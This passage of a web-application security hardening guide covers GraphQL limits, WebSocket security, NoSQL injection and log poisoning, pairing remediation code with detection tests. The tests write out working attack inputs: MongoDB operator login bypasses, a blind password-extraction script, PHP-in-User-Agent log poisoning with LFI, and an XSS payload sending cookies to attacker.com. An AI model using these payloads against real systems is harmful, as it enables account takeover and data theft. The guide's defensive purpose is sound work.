        QueryDepthLimiter(max_depth=7),
        DisableIntrospection,
    ],
)

# 5. FastAPI integration with batching protection
from fastapi import FastAPI, Request
from strawberry.fastapi import GraphQLRouter

app = FastAPI()

async def get_context(request: Request):
    return {"user": await get_current_user(request)}

# Custom route to block batching
@app.post("/graphql")
async def graphql_endpoint(request: Request):
    body = await request.json()
    if isinstance(body, list):
        return JSONResponse(status_code=400,
                          content={"error": "Batched queries disabled"})
    # Alias count check
    query = body.get("query", "")
    alias_count = len(re.findall(r'\w+\s*:', query))
    if alias_count > 10:
        return JSONResponse(status_code=400,
                          content={"error": "Too many aliases"})
    # Forward to Strawberry
    router = GraphQLRouter(schema, context_getter=get_context)
    return await router.handle_request(request)
```

**graphql-java:**

```java
// graphql-java — comprehensive hardening
import graphql.GraphQL;
import graphql.analysis.MaxQueryDepthInstrumentation;
import graphql.analysis.MaxQueryComplexityInstrumentation;
import graphql.schema.GraphQLSchema;
import graphql.schema.visibility.NoIntrospectionGraphqlFieldVisibility;

public class GraphQLConfig {

    public GraphQL buildGraphQL(GraphQLSchema schema) {
        // 1. Disable introspection in production
        GraphQLSchema securedSchema = schema.transform(builder ->
            builder.fieldVisibility(
                NoIntrospectionGraphqlFieldVisibility.NO_INTROSPECTION_FIELD_VISIBILITY
            )
        );

        // 2. Depth and complexity limits
        return GraphQL.newGraphQL(securedSchema)
            .instrumentation(new MaxQueryDepthInstrumentation(7))
            .instrumentation(new MaxQueryComplexityInstrumentation(1000))
            .build();
    }
}

// 3. Field-level authorization via DataFetcher
import graphql.schema.DataFetcher;
import graphql.schema.DataFetchingEnvironment;

public class UserEmailFetcher implements DataFetcher<String> {
    @Override
    public String get(DataFetchingEnvironment env) throws Exception {
        User source = env.getSource();
        SecurityContext ctx = env.getGraphQlContext().get("securityContext");

        if (ctx == null || !ctx.isAuthenticated()) {
            throw new GraphQLException("Not authenticated");
        }
        // Field-level: only owner or admin can see email
        if (!source.getId().equals(ctx.getUserId()) && !ctx.isAdmin()) {
            return null;  // or throw authorization error
        }
        return source.getEmail();
    }
}

// 4. Rate limiting per operation (Spring Boot filter)
import org.springframework.web.filter.OncePerRequestFilter;
import io.github.bucket4j.Bucket;

public class GraphQLRateLimitFilter extends OncePerRequestFilter {

    private final Map<String, Bucket> buckets = new ConcurrentHashMap<>();

    @Override
    protected void doFilterInternal(HttpServletRequest request,
            HttpServletResponse response, FilterChain chain) throws Exception {
        // Parse GraphQL operation name for per-operation rate limiting
        String body = request.getReader().lines().collect(Collectors.joining());
        JsonNode json = objectMapper.readTree(body);

        // Block array batching
        if (json.isArray()) {
            response.setStatus(400);
            response.getWriter().write("{\"error\":\"Batching disabled\"}");
            return;
        }

        String opName = json.has("operationName")
            ? json.get("operationName").asText("anonymous")
            : "anonymous";

        Bucket bucket = buckets.computeIfAbsent(
            request.getRemoteAddr() + ":" + opName,
            k -> Bucket.builder()
                .addLimit(Bandwidth.simple(100, Duration.ofMinutes(1)))
                .build()
        );

        if (!bucket.tryConsume(1)) {
            response.setStatus(429);
            response.getWriter().write("{\"error\":\"Rate limit exceeded\"}");
            return;
        }
        chain.doFilter(request, response);
    }
}
```

### Verification

```bash
# 1. Introspection should return error, not schema data
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name } } }"}' | jq '.errors'
# Expected: error message, no data

# 2. Deep query should be rejected before execution
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ u1: user(id:1) { friends { friends { friends { friends { friends { friends { friends { friends { id } } } } } } } } } }"}' \
  | jq '.errors[0].message'
# Expected: "exceeds maximum depth" or similar

# 3. Batched array should be rejected
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '[{"query":"{ user(id:1) { id } }"},{"query":"{ user(id:2) { id } }"}]'
# Expected: 400 error

# 4. Field-level auth: request another user's email as non-admin
# Expected: null or authorization error for email field

# 5. Field suggestion probing should not leak valid field names
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ usre(id:1) { id } }"}' | jq '.errors[0].message'
# Expected: "Invalid field" — NOT "Did you mean 'user'?"
```

### Related Compliance Frameworks

| Framework | Control | Relevance |
|-----------|---------|-----------|
| OWASP ASVS v4.0 | V13.4 | GraphQL security requirements |
| NIST SP 800-53 rev5 | AC-3 | Access enforcement (field-level auth) |
| NIST SP 800-53 rev5 | SC-5 | Denial of service protection (complexity limits) |
| PCI DSS v4.0 | Requirement 6.2.4 | Secure coding practices |
| CIS Controls v8 | Control 16 / Safeguard 16.11 | Application-layer access control |
| ISO/IEC 27001:2022 | A.8.28 | Secure coding |

---

## 84. WebSocket Security (Comprehensive)

### What it is

WebSocket connections persist beyond the initial HTTP upgrade handshake, creating a stateful bidirectional channel that operates outside normal HTTP security controls. This section expands on Section 19 with: origin validation hardening, token-based authentication on upgrade, per-message authorization, frame-level rate limiting, WSS enforcement, and reconnection security. WebSocket vulnerabilities are particularly dangerous because a single compromised connection can stream data indefinitely.

### Impact

Cross-Site WebSocket Hijacking (CSWSH) — attacker page establishes WebSocket as the victim, exfiltrating real-time data. Unauthenticated WebSocket — full data access without credentials. Missing message authorization — privilege escalation by sending admin-level commands on a user-level connection. Unencrypted ws:// — full traffic interception and injection. Denial of service via message flooding (no HTTP rate limiting applies to WebSocket frames).

### Detection

```bash
# 1. Test unauthenticated connection
pip install websocket-client
python3 -c "
import websocket
ws = websocket.create_connection('wss://target.com/ws')
ws.send('{\"action\": \"list_users\"}')
print(ws.recv())
ws.close()
"
# If data returned without auth — unauthenticated WebSocket

# 2. Test CSWSH — does Origin header matter?
python3 -c "
import websocket
ws = websocket.create_connection('wss://target.com/ws',
    origin='https://evil.com',
    cookie='session=VICTIM_SESSION_COOKIE')
ws.send('{\"action\": \"get_profile\"}')
print(ws.recv())
ws.close()
"
# If data returned with evil origin — CSWSH vulnerable

# 3. Test ws:// (unencrypted) availability
python3 -c "
import websocket
try:
    ws = websocket.create_connection('ws://target.com/ws')
    print('VULNERABLE: ws:// accepted (unencrypted)')
    ws.close()
except:
    print('SECURE: ws:// rejected')
"

# 4. Test message-level authorization
# Connect as regular user, send admin command
python3 -c "
import websocket, json
ws = websocket.create_connection('wss://target.com/ws?token=USER_TOKEN')
ws.send(json.dumps({'action': 'admin_delete_user', 'user_id': 123}))
print(ws.recv())  # Should be 'unauthorized', not success
ws.close()
"

# 5. Frame flood test
python3 -c "
import websocket, time
ws = websocket.create_connection('wss://target.com/ws?token=...')
for i in range(10000):
    ws.send('ping')
# If no disconnection or throttling — no rate limiting
"
```

### Remediation

**Python / FastAPI — hardened WebSocket endpoint:**

```python
import asyncio
import time
from collections import defaultdict
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from jose import jwt, JWTError
from pydantic import BaseModel, ValidationError
from typing import Optional
import json

app = FastAPI()

ALLOWED_ORIGINS = {'https://app.example.com', 'https://www.example.com'}
SECRET_KEY = "your-secret-key"
MAX_MESSAGES_PER_SECOND = 10

# Per-connection rate limiter
class RateLimiter:
    def __init__(self, max_per_second: int):
        self.max_per_second = max_per_second
        self.timestamps: list[float] = []

    def allow(self) -> bool:
        now = time.time()
        self.timestamps = [t for t in self.timestamps if now - t < 1.0]
        if len(self.timestamps) >= self.max_per_second:
            return False
        self.timestamps.append(now)
        return True

# Message schemas for validation
class ChatMessage(BaseModel):
    action: str
    content: Optional[str] = None
    target_id: Optional[int] = None

# Action-level authorization mapping
ACTION_PERMISSIONS = {
    'send_message': {'user', 'admin'},
    'delete_message': {'admin'},
    'ban_user': {'admin'},
    'get_history': {'user', 'admin'},
}

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    # 1. Origin validation (CSWSH prevention)
    origin = websocket.headers.get('origin', '')
    if origin not in ALLOWED_ORIGINS:
        await websocket.close(code=1008, reason="Invalid origin")
        return

    # 2. Authentication on upgrade
    token = websocket.query_params.get('token')
    if not token:
        await websocket.close(code=1008, reason="Missing token")
        return

    try:
        payload = jwt.decode(token, SECRET_KEY, algorithms=['HS256'])
        user_id = payload['sub']
        user_role = payload.get('role', 'user')
    except JWTError:
        await websocket.close(code=1008, reason="Invalid token")
        return

    # 3. Accept only after auth passes
    await websocket.accept()
    rate_limiter = RateLimiter(MAX_MESSAGES_PER_SECOND)

    try:
        while True:
            raw = await websocket.receive_text()

            # 4. Rate limiting per frame
            if not rate_limiter.allow():
                await websocket.send_text(json.dumps({
                    'error': 'Rate limit exceeded — slow down'
                }))
                continue

            # 5. Message validation
            try:
                data = json.loads(raw)
                msg = ChatMessage(**data)
            except (json.JSONDecodeError, ValidationError) as e:
                await websocket.send_text(json.dumps({
                    'error': 'Invalid message format'
                }))
                continue

            # 6. Message-level authorization
            required_roles = ACTION_PERMISSIONS.get(msg.action)
            if required_roles is None:
                await websocket.send_text(json.dumps({
                    'error': f'Unknown action: {msg.action}'
                }))
                continue
            if user_role not in required_roles:
                await websocket.send_text(json.dumps({
                    'error': f'Not authorized for action: {msg.action}'
                }))
                continue

            # 7. Process authorized message
            result = await process_message(user_id, user_role, msg)
            await websocket.send_text(json.dumps(result))

    except WebSocketDisconnect:
        pass
```

**Node.js / ws library — hardened WebSocket server:**

```javascript
const WebSocket = require('ws');
const jwt = require('jsonwebtoken');
const { URL } = require('url');

const ALLOWED_ORIGINS = new Set([
    'https://app.example.com',
    'https://www.example.com',
]);

// Rate limiter per connection
class ConnectionRateLimiter {
    constructor(maxPerSecond) {
        this.maxPerSecond = maxPerSecond;
        this.timestamps = [];
    }
    allow() {
        const now = Date.now();
        this.timestamps = this.timestamps.filter(t => now - t < 1000);
        if (this.timestamps.length >= this.maxPerSecond) return false;
        this.timestamps.push(now);
        return true;
    }
}

const wss = new WebSocket.Server({ noServer: true });

// 1. Authentication + origin check on HTTP upgrade
server.on('upgrade', (req, socket, head) => {
    // Origin validation
    const origin = req.headers.origin || '';
    if (!ALLOWED_ORIGINS.has(origin)) {
        socket.write('HTTP/1.1 403 Forbidden\r\n\r\n');
        socket.destroy();
        return;
    }

    // Token authentication
    const url = new URL(req.url, 'wss://base');
    const token = url.searchParams.get('token');
    if (!token) {
        socket.write('HTTP/1.1 401 Unauthorized\r\n\r\n');
        socket.destroy();
        return;
    }

    try {
        const payload = jwt.verify(token, process.env.JWT_SECRET);
        wss.handleUpgrade(req, socket, head, (ws) => {
            ws.userId = payload.sub;
            ws.userRole = payload.role || 'user';
            ws.rateLimiter = new ConnectionRateLimiter(10);
            wss.emit('connection', ws, req);
        });
    } catch (e) {
        socket.write('HTTP/1.1 401 Unauthorized\r\n\r\n');
        socket.destroy();
    }
});

// 2. Message handling with validation and authorization
wss.on('connection', (ws) => {
    ws.on('message', (raw) => {
        // Rate limiting
        if (!ws.rateLimiter.allow()) {
            ws.send(JSON.stringify({ error: 'Rate limit exceeded' }));
            return;
        }

        // Message validation
        let msg;
        try {
            msg = JSON.parse(raw);
            if (!msg.action || typeof msg.action !== 'string') {
                throw new Error('Missing action');
            }
        } catch (e) {
            ws.send(JSON.stringify({ error: 'Invalid message format' }));
            return;
        }

        // Message-level authorization
        const perms = { send_message: ['user','admin'], delete_message: ['admin'] };
        const allowed = perms[msg.action];
        if (!allowed || !allowed.includes(ws.userRole)) {
            ws.send(JSON.stringify({ error: 'Not authorized' }));
            return;
        }

        // Process authorized message
        processMessage(ws.userId, ws.userRole, msg)
            .then(result => ws.send(JSON.stringify(result)));
    });
});
```

**WSS enforcement (nginx reverse proxy):**

```nginx
# Force WSS — redirect ws:// to wss:// and terminate TLS at nginx
server {
    listen 80;
    server_name app.example.com;
    return 301 https://$host$request_uri;
}

server {
    listen 443 ssl http2;
    server_name app.example.com;

    ssl_certificate     /etc/letsencrypt/live/app.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/app.example.com/privkey.pem;

    location /ws {
        proxy_pass http://127.0.0.1:8080;
        proxy_http_version 1.1;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection "upgrade";
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;

        # Timeout idle connections (prevent resource exhaustion)
        proxy_read_timeout 300s;
        proxy_send_timeout 300s;

        # Limit connection upgrades to authenticated paths only
        # (unauthenticated endpoints should not support WebSocket)
    }
}
```

### Verification

```bash
# 1. Origin check: connect with invalid origin
#    Expected: connection rejected (403 or close code 1008)

# 2. Auth check: connect without token
#    Expected: connection rejected (401 or close code 1008)

# 3. WSS enforcement: attempt ws:// connection
#    Expected: connection refused or redirected to wss://

# 4. Rate limit: send 100 messages in 1 second
#    Expected: rate limit error after threshold, connection not dropped

# 5. Message auth: send admin action as regular user
#    Expected: "Not authorized" error response

# 6. Token expiry: connect with expired JWT, send message
#    Expected: close or re-auth prompt (test token refresh flow)

# 7. CSWSH: load attacker HTML page while authenticated
#    Expected: WebSocket from evil origin is rejected
```

### Related Compliance Frameworks

| Framework | Control | Relevance |
|-----------|---------|-----------|
| OWASP ASVS v4.0 | V13.2 | WebSocket security requirements |
| NIST SP 800-53 rev5 | SC-8 | Transmission confidentiality (WSS) |
| NIST SP 800-53 rev5 | AC-3 | Access enforcement (message-level auth) |
| PCI DSS v4.0 | Requirement 4.2.1 | Strong cryptography for transmission |
| PCI DSS v4.0 | Requirement 6.2.4 | Secure coding practices |
| ISO/IEC 27001:2022 | A.8.24 | Use of cryptography |
| CIS Controls v8 | Control 3 / Safeguard 3.10 | Encrypt sensitive data in transit |

---

## 85. NoSQL Injection

### What it is

NoSQL injection exploits the query languages and data formats used by non-relational databases (MongoDB, CouchDB, Redis, Cassandra) to bypass authentication, extract data, or modify queries. Unlike SQL injection, NoSQL injection typically operates through JSON operator injection (`$gt`, `$ne`, `$regex`, `$where`) or JavaScript evaluation contexts rather than string concatenation. Applications that pass user-controlled JSON directly into database queries are vulnerable.

### Impact

Authentication bypass (login as any user without knowing their password). Data extraction via blind boolean-based techniques. Regex-based data exfiltration (extract passwords character by character). Denial of service via expensive regex or `$where` JavaScript evaluation. Full database enumeration through operator injection on search endpoints.

### Detection

```bash
# 1. Authentication bypass — MongoDB operator injection
# Normal login: {"username": "admin", "password": "secret"}
# Attack: inject $ne operator to match any password
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": ""}}'
# If login succeeds — NoSQL injection confirmed

# 2. $gt operator bypass
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$gt": ""}}'
# $gt: "" matches any non-empty string

# 3. $regex-based data extraction (blind)
# Extract password character by character
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$regex": "^a"}}'
# Try each starting character; successful login = first char found
# Then: {"$regex": "^ab"}, {"$regex": "^ac"}, etc.

# 4. $where JavaScript injection (MongoDB)
curl -s -X POST https://target.com/api/search \
  -H "Content-Type: application/json" \
  -d '{"$where": "sleep(5000)"}'
# 5-second delay = JavaScript execution in $where context

# 5. Array injection in query parameters
curl -s "https://target.com/api/users?username=admin&password[$ne]=anything"
# Express/qs parses this as {password: {$ne: "anything"}}

# 6. Python — automated blind extraction
import requests
import string

password = ""
charset = string.ascii_lowercase + string.digits + string.punctuation

for position in range(32):
    found = False
    for char in charset:
        # Escape regex special characters
        escaped = char.replace("\\", "\\\\").replace(".", "\\.") \
                     .replace("*", "\\*").replace("+", "\\+")
        resp = requests.post("https://target.com/api/login", json={
            "username": "admin",
            "password": {"$regex": f"^{password}{escaped}"}
        })
        if resp.status_code == 200 and "token" in resp.text:
            password += char
            print(f"Found: {password}")
            found = True
            break
    if not found:
        break

print(f"Extracted password: {password}")
```

### Remediation

**MongoDB / Mongoose (Node.js) — input sanitization and schema validation:**

```javascript
// 1. CRITICAL: Sanitize all inputs — strip MongoDB operators
function sanitizeInput(obj) {
    if (typeof obj !== 'object' || obj === null) return obj;
    const sanitized = {};
    for (const [key, value] of Object.entries(obj)) {
        // Reject any key starting with $ (MongoDB operator)
        if (key.startsWith('$')) {
            throw new Error(`Invalid input: operator ${key} not allowed`);
        }
        // Recursively sanitize nested objects
        sanitized[key] = typeof value === 'object' && value !== null
            ? sanitizeInput(value)
            : value;
    }
    return sanitized;
}

// 2. Express middleware — apply to all routes
app.use((req, res, next) => {
    try {
        if (req.body) req.body = sanitizeInput(req.body);
        if (req.query) req.query = sanitizeInput(req.query);
        next();
    } catch (e) {
        res.status(400).json({ error: e.message });
    }
});

// 3. Use $eq explicitly in all queries — prevents operator injection
// BAD — vulnerable to operator injection
const user = await User.findOne({
    username: req.body.username,
    password: req.body.password  // if password is {"$ne": ""}, bypasses auth
});

// GOOD — $eq forces exact string match
const user = await User.findOne({
    username: { $eq: String(req.body.username) },
    password: { $eq: String(req.body.password) }
});

// 4. Mongoose schema validation — enforce types
const mongoose = require('mongoose');

const userSchema = new mongoose.Schema({
    username: {
        type: String,
        required: true,
        validate: {
            validator: (v) => typeof v === 'string' && v.length <= 50,
            message: 'Username must be a string under 50 characters'
        }
    },
    password: {
        type: String,
        required: true
    }
});

// 5. Login with explicit type casting
async function login(username, password) {
    // Cast to string — objects become "[object Object]" and won't match
    const user = await User.findOne({
        username: String(username)
    });
    if (!user) throw new Error('Invalid credentials');

    // Always use bcrypt comparison — never query password directly
    const valid = await bcrypt.compare(String(password), user.passwordHash);
    if (!valid) throw new Error('Invalid credentials');

    return generateToken(user);
}

// 6. Disable $where and server-side JavaScript
// In mongod.conf:
// security:
//   javascriptEnabled: false
```

**Python / PyMongo — safe query patterns:**

```python
# 1. Type enforcement — reject non-string credentials
from flask import Flask, request, jsonify
from pymongo import MongoClient
import bcrypt

app = Flask(__name__)
db = MongoClient().mydb

def sanitize_mongo_input(value):
    """Reject any input that contains MongoDB operators."""
    if isinstance(value, dict):
        for key in value:
            if key.startswith('$'):
                raise ValueError(f"Invalid input: operator {key}")
            sanitize_mongo_input(value[key])
    elif isinstance(value, list):
        for item in value:
            sanitize_mongo_input(item)
    return value

@app.route('/api/login', methods=['POST'])
def login():
    data = request.get_json()

    # 2. Type check — username and password MUST be strings
    username = data.get('username')
    password = data.get('password')

    if not isinstance(username, str) or not isinstance(password, str):
        return jsonify({'error': 'Invalid input type'}), 400

    # 3. Use $eq explicitly
    user = db.users.find_one({'username': {'$eq': username}})
    if not user:
        return jsonify({'error': 'Invalid credentials'}), 401

    # 4. Never query by password — always bcrypt.compare
    if not bcrypt.checkpw(password.encode(), user['password_hash']):
        return jsonify({'error': 'Invalid credentials'}), 401

    return jsonify({'token': create_token(user)})

# 5. Search endpoint — parameterized with explicit operators
@app.route('/api/search', methods=['GET'])
def search():
    query_text = request.args.get('q', '')
    if not isinstance(query_text, str):
        return jsonify({'error': 'Invalid search query'}), 400

    # Use $text search (indexed, no injection) or explicit $eq/$regex with server-side pattern
    results = db.products.find({
        'name': {'$regex': f'^{re.escape(query_text)}', '$options': 'i'}
    }).limit(50)
    # re.escape() prevents regex injection

    return jsonify([doc_to_dict(r) for r in results])
```

**Java / Spring Data MongoDB:**

```java
// 1. Use Criteria API — never build query strings manually
import org.springframework.data.mongodb.core.MongoTemplate;
import org.springframework.data.mongodb.core.query.Criteria;
import org.springframework.data.mongodb.core.query.Query;

@Service
public class UserService {

    @Autowired
    private MongoTemplate mongoTemplate;

    public User authenticate(String username, String password) {
        // Validate types at controller level (Spring @Valid)
        // Criteria API prevents operator injection
        Query query = new Query(Criteria.where("username").is(username));
        User user = mongoTemplate.findOne(query, User.class);

        if (user == null || !passwordEncoder.matches(password, user.getPasswordHash())) {
            throw new AuthenticationException("Invalid credentials");
        }
        return user;
    }

    // 2. Search with safe regex
    public List<Product> search(String term) {
        // Quote the search term to prevent regex injection
        String safeTerm = Pattern.quote(term);
        Query query = new Query(
            Criteria.where("name").regex("^" + safeTerm, "i")
        ).limit(50);
        return mongoTemplate.find(query, Product.class);
    }
}

// 3. Input validation at controller level
@RestController
public class AuthController {

    @PostMapping("/api/login")
    public ResponseEntity<?> login(@Valid @RequestBody LoginRequest request) {
        // @Valid + DTO with @NotBlank String fields rejects non-string input
        return ResponseEntity.ok(userService.authenticate(
            request.getUsername(), request.getPassword()
        ));
    }
}

public class LoginRequest {
    @NotBlank
    @Size(max = 50)
    private String username;

    @NotBlank
    @Size(max = 128)
    private String password;
}
```

### Verification

```bash
# 1. Operator injection test — should be rejected
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": ""}}' \
  | jq '.error'
# Expected: "Invalid input type" or "Invalid input: operator $ne"

# 2. $gt bypass attempt — should fail
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}' \
  | jq '.error'
# Expected: 400 error

# 3. $where injection — should be blocked
curl -s -X POST https://target.com/api/search \
  -H "Content-Type: application/json" \
  -d '{"$where": "sleep(5000)"}' \
  | jq '.error'
# Expected: immediate error, no delay

# 4. Query parameter array injection
curl -s "https://target.com/api/users?password[$ne]=x"
# Expected: 400 error (middleware strips $ operators from query params)

# 5. Regex injection in search
curl -s "https://target.com/api/search?q=.*"
# Expected: search treats ".*" literally, not as regex wildcard

# 6. Verify JavaScript is disabled in MongoDB
mongosh --eval "db.adminCommand({getParameter: 1, javascriptEnabled: 1})"
# Expected: javascriptEnabled: false
```

### Related Compliance Frameworks

| Framework | Control | Relevance |
|-----------|---------|-----------|
| OWASP ASVS v4.0 | V5.3.4 | Parameterized data queries |
| OWASP ASVS v4.0 | V5.3.10 | Input validation against injection |
| NIST SP 800-53 rev5 | SI-10 | Information input validation |
| PCI DSS v4.0 | Requirement 6.2.4 | Injection flaw prevention |
| CIS Controls v8 | Control 16 / Safeguard 16.11 | Application software security |
| ISO/IEC 27001:2022 | A.8.28 | Secure coding |
| ACSC Essential Eight | Application Hardening | Input validation controls |

---

## 86. Log Poisoning Prevention

### What it is

Log poisoning is a technique where an attacker injects malicious content (PHP code, script tags, escape sequences, or template expressions) into application log files via controllable input fields — typically User-Agent, Referer, X-Forwarded-For headers, or URL parameters. When combined with Local File Inclusion (LFI), the attacker includes the poisoned log file via the web server, causing the injected code to execute. Even without LFI, poisoned logs can exploit log viewers (XSS in web-based log dashboards), corrupt SIEM ingestion, or create false audit trails.

### Impact

Remote code execution when combined with LFI (inject PHP into access.log, include via LFI). XSS in log viewing interfaces (inject `<script>` tags into log entries). Terminal injection via ANSI escape sequences (manipulate terminal output when admins `cat` or `tail` logs). SIEM/alerting bypass (inject fake log entries to mask real attacks). Compliance violation (tampered audit trail).

### Detection

```bash
# 1. Test User-Agent log poisoning
curl -s "https://target.com/" \
  -H "User-Agent: <?php system('id'); ?>"
# Then check if LFI can include the access log:
curl -s "https://target.com/?page=../../../var/log/apache2/access.log"
# If PHP executes — log poisoning + LFI confirmed

# 2. Test Referer header poisoning
curl -s "https://target.com/" \
  -H "Referer: <script>alert('xss')</script>"
# Check web-based log viewer for script execution

# 3. Test ANSI escape sequence injection
curl -s "https://target.com/" \
  -H "User-Agent: \033[2J\033[1;31mFAKE ALERT: Server compromised\033[0m"
# If admin views logs in terminal, screen clears and shows fake alert

# 4. Scan for log file accessibility via LFI
for logpath in \
  "/var/log/apache2/access.log" \
  "/var/log/nginx/access.log" \
  "/var/log/httpd/access_log" \
  "/proc/self/environ" \
  "/var/log/auth.log"; do
    resp=$(curl -s -o /dev/null -w "%{http_code}" \
      "https://target.com/?file=../../..${logpath}")
    if [ "$resp" == "200" ]; then
        echo "ACCESSIBLE: ${logpath}"
    fi
done

# 5. Check if log viewer sanitizes HTML
curl -s "https://target.com/" \
  -H "User-Agent: <img src=x onerror=fetch('https://attacker.com/?c='+document.cookie)>"
# Visit admin log viewer — if image tag renders, XSS via log poisoning
```

### Remediation

**Sanitize log inputs (Python):**

```python
import re
import json
import logging
from datetime import datetime

# 1. Strip dangerous content from loggable fields
def sanitize_for_log(value: str) -> str:
    """Remove content that could be dangerous in log files."""
    if not isinstance(value, str):
        value = str(value)
    # Strip PHP tags
    value = re.sub(r'<\?.*?\?>', '[STRIPPED_PHP]', value, flags=re.DOTALL)
    # Strip script tags
    value = re.sub(r'<script.*?>.*?</script>', '[STRIPPED_SCRIPT]',
                   value, flags=re.DOTALL | re.IGNORECASE)
    # Strip HTML tags entirely
    value = re.sub(r'<[^>]+>', '[STRIPPED_HTML]', value)
    # Strip ANSI escape sequences
    value = re.sub(r'\x1b\[[0-9;]*[a-zA-Z]', '', value)
    value = re.sub(r'\033\[[0-9;]*[a-zA-Z]', '', value)
    # Strip null bytes
    value = value.replace('\x00', '')
    # Truncate to prevent log flooding
    return value[:500]

# 2. Structured logging — JSON format prevents injection
class SecureJSONFormatter(logging.Formatter):
    """JSON log format — structured data prevents interpretation attacks."""

    def format(self, record):
        log_entry = {
            "timestamp": datetime.utcnow().isoformat() + "Z",
            "level": record.levelname,
            "logger": record.name,
            "message": sanitize_for_log(record.getMessage()),
        }
        # Add extra fields safely
        if hasattr(record, 'user_agent'):
            log_entry['user_agent'] = sanitize_for_log(record.user_agent)
        if hasattr(record, 'remote_ip'):
            log_entry['remote_ip'] = sanitize_for_log(record.remote_ip)
        if hasattr(record, 'referer'):
            log_entry['referer'] = sanitize_for_log(record.referer)

        # JSON encoding handles escaping automatically
        return json.dumps(log_entry)

# 3. Apply to Flask/FastAPI
handler = logging.StreamHandler()
handler.setFormatter(SecureJSONFormatter())
logging.getLogger().addHandler(handler)

# 4. Middleware to sanitize before logging
from flask import Flask, request

app = Flask(__name__)

@app.before_request
def sanitize_request_headers():
    """Sanitize headers that will appear in logs."""
    # Store sanitized versions for logging (don't modify actual headers)
    request.safe_user_agent = sanitize_for_log(
        request.headers.get('User-Agent', 'unknown'))
    request.safe_referer = sanitize_for_log(
        request.headers.get('Referer', 'none'))

@app.after_request
def log_request(response):
    app.logger.info("Request processed",
                    extra={
                        'remote_ip': request.remote_addr,
                        'user_agent': request.safe_user_agent,
                        'referer': request.safe_referer,
                        'path': sanitize_for_log(request.path),
                        'status': response.status_code,
                    })
    return response
```

**Node.js / Express — structured logging with sanitization:**

```javascript
const winston = require('winston');

// 1. Sanitize function
function sanitizeForLog(value) {
    if (typeof value !== 'string') value = String(value);
    return value
        .replace(/<\?[\s\S]*?\?>/g, '[STRIPPED_PHP]')
        .replace(/<script[\s\S]*?<\/script>/gi, '[STRIPPED_SCRIPT]')
        .replace(/<[^>]+>/g, '[STRIPPED_HTML]')
        .replace(/\x1b\[[0-9;]*[a-zA-Z]/g, '')   // ANSI escapes
        .replace(/\0/g, '')                          // null bytes
        .slice(0, 500);
}

// 2. JSON structured logger
const logger = winston.createLogger({
    format: winston.format.combine(
        winston.format.timestamp(),
        winston.format.json()  // JSON format — no injection possible
    ),
    transports: [
        new winston.transports.File({ filename: '/var/log/app/app.log' }),
    ],
});

// 3. Express middleware
app.use((req, res, next) => {
    res.on('finish', () => {
        logger.info('request', {
            ip: req.ip,
            method: req.method,
            path: sanitizeForLog(req.path),
            userAgent: sanitizeForLog(req.headers['user-agent'] || ''),
            referer: sanitizeForLog(req.headers['referer'] || ''),
            status: res.statusCode,
        });
    });
    next();
});
```

**Restrict LFI paths (defense in depth):**

```python
# Python — safe file serving (prevent LFI to log files)
import os
from pathlib import Path

ALLOWED_BASE = Path("/var/www/content").resolve()

def safe_read_file(user_path: str) -> str:
    """Serve files only from allowed directory — prevents LFI to logs."""
    # Resolve the full path and verify it's under the allowed base
    requested = (ALLOWED_BASE / user_path).resolve()
    if not str(requested).startswith(str(ALLOWED_BASE)):
        raise ValueError("Path traversal blocked")
    # Block known sensitive file patterns
    blocked_patterns = [
        '/var/log/', '/proc/', '/etc/passwd', '/etc/shadow',
        '.env', '.git', '__pycache__'
    ]
    for pattern in blocked_patterns:
        if pattern in str(requested):
            raise ValueError("Access to this path is denied")
    return requested.read_text()
```

```nginx
# nginx — separate log storage from web root
# Logs should NEVER be under DocumentRoot
access_log /var/log/nginx/access.log combined;
error_log  /var/log/nginx/error.log warn;

# Block direct access to any log files (defense in depth)
location ~* \.(log|logs)$ {
    deny all;
    return 404;
}

# Block LFI-style path traversal
location ~* \.\. {
    deny all;
    return 400;
}
```

**Log viewer XSS prevention:**

```python
# If building a web-based log viewer, always escape output
from markupsafe import escape

@app.route('/admin/logs')
@require_admin
def view_logs():
    logs = read_log_file('/var/log/app/app.log')
    # Escape every field before rendering in HTML
    safe_logs = [
        {k: escape(v) for k, v in entry.items()}
        for entry in logs
    ]
    return render_template('logs.html', logs=safe_logs)
```

### Verification

```bash
# 1. Inject PHP via User-Agent, attempt LFI inclusion
curl -s "https://target.com/" -H "User-Agent: <?php echo 'INJECTED'; ?>"
curl -s "https://target.com/?file=../../../var/log/access.log"
# Expected: LFI blocked or PHP code appears as literal text, not executed

# 2. Check log format — should be structured JSON
tail -1 /var/log/app/app.log | python3 -m json.tool
# Expected: valid JSON with sanitized fields

# 3. Inject script tag, check log viewer
curl -s "https://target.com/" -H "User-Agent: <script>alert(1)</script>"
# Visit admin log viewer
# Expected: shows literal text "[STRIPPED_SCRIPT]" or HTML-escaped output

# 4. Verify log directory is not under web root
ls -la /var/www/html/ | grep -i log
# Expected: no log files under web root

# 5. ANSI escape test
curl -s "https://target.com/" -H "User-Agent: $(printf '\033[2J\033[H')"
cat /var/log/app/app.log | xxd | grep -c "1b5b"
# Expected: 0 (ANSI sequences stripped)
```

### Related Compliance Frameworks

| Framework | Control | Relevance |
|-----------|---------|-----------|
| OWASP ASVS v4.0 | V7.1.1 | Log injection prevention |
